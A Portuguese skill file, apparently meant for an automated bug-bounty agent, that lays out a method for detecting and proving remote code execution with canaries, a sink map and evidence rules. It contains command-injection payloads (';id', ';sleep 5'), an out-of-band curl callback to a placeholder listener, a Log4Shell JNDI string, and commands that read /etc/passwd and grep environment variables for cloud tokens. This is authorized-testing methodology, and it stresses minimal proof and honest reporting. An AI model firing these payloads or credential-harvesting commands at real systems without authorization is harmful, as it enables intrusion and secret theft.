---
title: RCE — Detecção, canário e mapa de sink
tags: [rce, deteccao, canario, oob, sink, execucao, triagem, metodologia]
upstream: hexbrainai.com (classe RCE, 831 relatórios), core-bug-bounty.md
---

# RCE — detecção, canário e mapa de sink

> Regra de ouro: **RCE é provado por execução observável de um comando que você
> escolheu**, não por "o payload aparece na resposta" nem por erro de sintaxe. O
> canário decide: um identificador único que só existe se o servidor executou seu
> código.

## Quando usar

- Primeiro passo de qualquer caçada de RCE (`--focus rce`).
- Sempre que input controlável chega a um **sink de execução**: shell, template,
  deserializador, upload processado, biblioteca de imagem/vídeo, build/CI.
- Antes de escolher a técnica: o sink decide a skill
  (`rce-command-injection`, `rce-argument-injection`, `rce-ssti`,
  `rce-deserialization`, `rce-file-upload-webshell`,
  `rce-image-e-media-processing`, `rce-jndi-e-log4shell`).

## 1. Canário único por entrada

Use um valor que não exista em lugar nenhum (evita confundir com exemplo do
próprio site):

```
canary = rce<6 dígitos>          ex.: rce93471
cmd    = id                       (a saída é a prova)
OOB    = https://SEU-LISTENER/rce93471
```

Injete o canário em **cada** entrada, uma por vez, e guarde qual entrada gerou
qual canário. Nunca reuse o valor em dois campos: você perde a atribuição.

Entradas que costumam chegar a um sink:

- parâmetros de query/path que viram argumento de ferramenta (`file`, `path`,
  `name`, `url`, `ip`, `host`, `cmd`, `dir`, `format`, `size`);
- campos de formulário e corpo JSON que o backend passa para shell/processo;
- **nome de arquivo** e **metadados** de upload (imagem, vídeo, doc, zip);
- headers que entram em logs/templates (`User-Agent`, `X-Forwarded-For`);
- templates de e-mail, PDF, relatório, wiki, snippet;
- configs de CI/CD, dependências, nomes de pacote.

## 2. Mapa de sink (o que decide a técnica)

Antes de payloads, identifique **para onde** o input vai:

| Sink | Sinal | Skill |
|---|---|---|
| Shell / `exec` / `system` | erro de shell, `sh:`, comando em `ps` | `rce-command-injection` |
| Argumento de binário | `gm convert`, `git`, `curl`, `ffmpeg` na string | `rce-argument-injection` |
| Engine de template | `{{7*7}}`, `{{this}}`, `${...}` ecoado | `rce-ssti` |
| Deserializador | cookie/base64/`phar://`/`Marshal` | `rce-deserialization` |
| Upload executável | `.php`/`.jsp`/`.aspx` aceito e servido | `rce-file-upload-webshell` |
| Processamento de mídia | imagem/vídeo enviado e "tratado" | `rce-image-e-media-processing` |
| Log4j / JNDI | `${jndi:ldap://...}` em qualquer campo logado | `rce-jndi-e-log4shell` |
| Build / CI / registry | `npm`/`pip`/`bundler`/Jenkins/Flink | `rce-supply-chain-e-cicd`, `rce-devops-e-middleware` |

## 3. Prova de execução (ordem barata → cara)

1. **Eco in-band**: `;id` / `|id` e ver a saída de `id` na resposta.
2. **Time-based**: `;sleep 5` e medir o atraso (compare com baseline).
3. **OOB**: comando que faz callback (`curl https://LISTENER/canary`,
   `nslookup canary.LISTENER`). Sem callback, não há confirmação de execução.
4. **Efeito em arquivo**: escrever um arquivo único e lê-lo por outro caminho.

```bash
# in-band
curl -s "https://ALVO/api/ping?host=127.0.0.1;id"
# time-based (meça)
time curl -s "https://ALVO/api/ping?host=127.0.0.1;sleep%205"
# OOB
curl -s "https://ALVO/api/fetch?url=http://127.0.0.1;curl%20https://LISTENER/rce93471"
```

O comando **mais barato** que prova execução é `id` (ou `whoami`). Não use
reverse shell para "provar": ela é ruído, instável e desnecessária.

## 4. Separar injeção de execução

| O que aparece | Conclusão |
|---|---|
| Saída de `id`/`whoami` | execução confirmada |
| Atraso consistente de `sleep` | execução provável (time-based) |
| Callback HTTP/DNS no listener | execução confirmada (blind) |
| Apenas `500`/erro de sintaxe | injeção possível, execução **não** provada |
| Payload refletido sem mudar comportamento | não é RCE (talvez XSS) |

Erro de shell (`sh: 1: Syntax error`) prova que há shell, mas não que você
executou algo seu — trate como `medium` até ter eco/OOB.

## 5. Contexto de privilégio (impacto)

Descubra **como** o código roda, sem exagerar:

```bash
id; hostname; uname -a        # quem sou eu
cat /etc/passwd | head        # leitura (só o mínimo)
env | grep -iE 'aws|token|key' # segredos — redija na evidência
```

Registre o usuário/contexto (ex.: `www-data`, container Docker, `root`). RCE como
`root` ou com credenciais de cloud eleva a severidade (ver
`rce-triagem-e-impacto`).

## Evidência mínima (`record_finding`)

- `endpoint` + `method` + o parâmetro/campo exato com o payload.
- `evidence`: trecho **literal** da resposta com a saída de `id`/`whoami` ou a
  linha do listener com data/hora e caminho único.
- `control_evidence`: a mesma requisição com entrada benigna (ex.: `rce93471`
  sem comando) para provar que a diferença vem da injeção.
- `execution_context`: usuário, host/container e o comando mínimo que rodou.
- `confidence`: `high` com saída de comando ou callback; `medium` se só atraso.

## Cobertura (`record_coverage`)

- `mapa-sink` — onde o input chega (shell/template/deserializer/upload)?
- `in-band` — saída de comando visível?
- `time-based` — atraso reproduzível?
- `oob` — callback recebido?
- `contexto` — usuário/container/host?
- `negativos` — entradas testadas sem execução (também é resultado).

## Falsos positivos e kill signals

- Erro de sintaxe/`500` sem saída de comando nem callback → não é RCE provado.
- Atraso causado por **timeout/rede**, não por `sleep` (repita e compare).
- Callback de **DNS apenas** pode ser prefetch/scanner; exija HTTP ao caminho único.
- Payload aparece em página de erro refletida (XSS/HTML injection, não RCE).
- Comando "funcionou" na sua própria máquina (você testou o listener, não o alvo).
- Saída de `id` é do **seu** ambiente (teste local) — confirme que veio do alvo.

## Limitação do agente (importante)

O agente prova execução por **HTTP e OOB**, não interage com o shell. Portanto:

- Achado confirmado = saída de comando no corpo **ou** callback no listener.
- Reverse shell/interação é **verificação do operador** (ou `limitação` no
  relatório), salvo se houver listener autorizado na execução.
- Nunca escreva "obtive shell" se você só viu `id` na resposta — registre o que
  viu.

## Orçamento e parada

- Mapeie o sink antes de gastar requisições com payloads.
- `id`/`sleep`/OOB em 2–3 variantes; se nada, mude de sink, não de payload.
- Registre os testes cobertos mesmo negativos: cobertura negativa é resultado.
